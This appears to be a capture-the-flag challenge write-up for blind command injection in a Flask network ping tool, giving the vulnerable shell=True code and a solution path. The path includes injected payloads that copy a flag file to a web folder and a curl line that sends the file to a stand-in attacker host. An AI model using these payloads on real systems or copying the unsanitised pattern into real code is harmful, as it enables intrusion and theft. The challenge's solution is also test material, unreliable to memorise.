# ACAP-062 — Network Diagnostic Portal

**Difficulty:** 2 — Practitioner
**Type:** offensive

## Scenario

A network diagnostic portal exposes a web-based ping tool that allows users to test host reachability by entering an IP address. The application runs on Python/Flask and invokes the system `ping` binary to check connectivity. The result page reports only whether the host was reachable or not, without echoing raw command output.

## Vulnerability

The `/ping` endpoint passes user-supplied input directly into a shell command string without any sanitisation, then executes it with `shell=True`:

```python
command = 'ping -c 2 ' + ip_address
stdout, stderr = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE).communicate()
```

Because the response only returns "Host is reachable!" or "Host is unreachable!", this is a blind injection context. However, the injected command can write output to a file within the web-accessible directory, or use out-of-band techniques (DNS/HTTP callback) to exfiltrate data. The flag is stored at `/FLAG.txt` inside the container, written at build time.

## Attack Path

1. Send a POST request to `/ping` with a shell metacharacter payload in `ip_address` that appends a command after the `ping` invocation. Use a semicolon or `$()` subshell to chain an arbitrary command:
   ```
   POST /ping HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   ip_address=127.0.0.1; cat /FLAG.txt > /app/static/flag.txt
   ```
2. Fetch the exfiltrated file directly via HTTP:
   ```
   GET /static/flag.txt HTTP/1.1
   ```
3. Alternatively, use an out-of-band callback to read the flag in a single step:
   ```
   ip_address=127.0.0.1; curl -d @/FLAG.txt https://attacker.example/
   ```

## Flag Location

The flag is written to `/FLAG.txt` inside the container at build time (`RUN echo -n $SECRET_FLAG > /FLAG.txt`). It is retrieved by reading that file via an injected command.
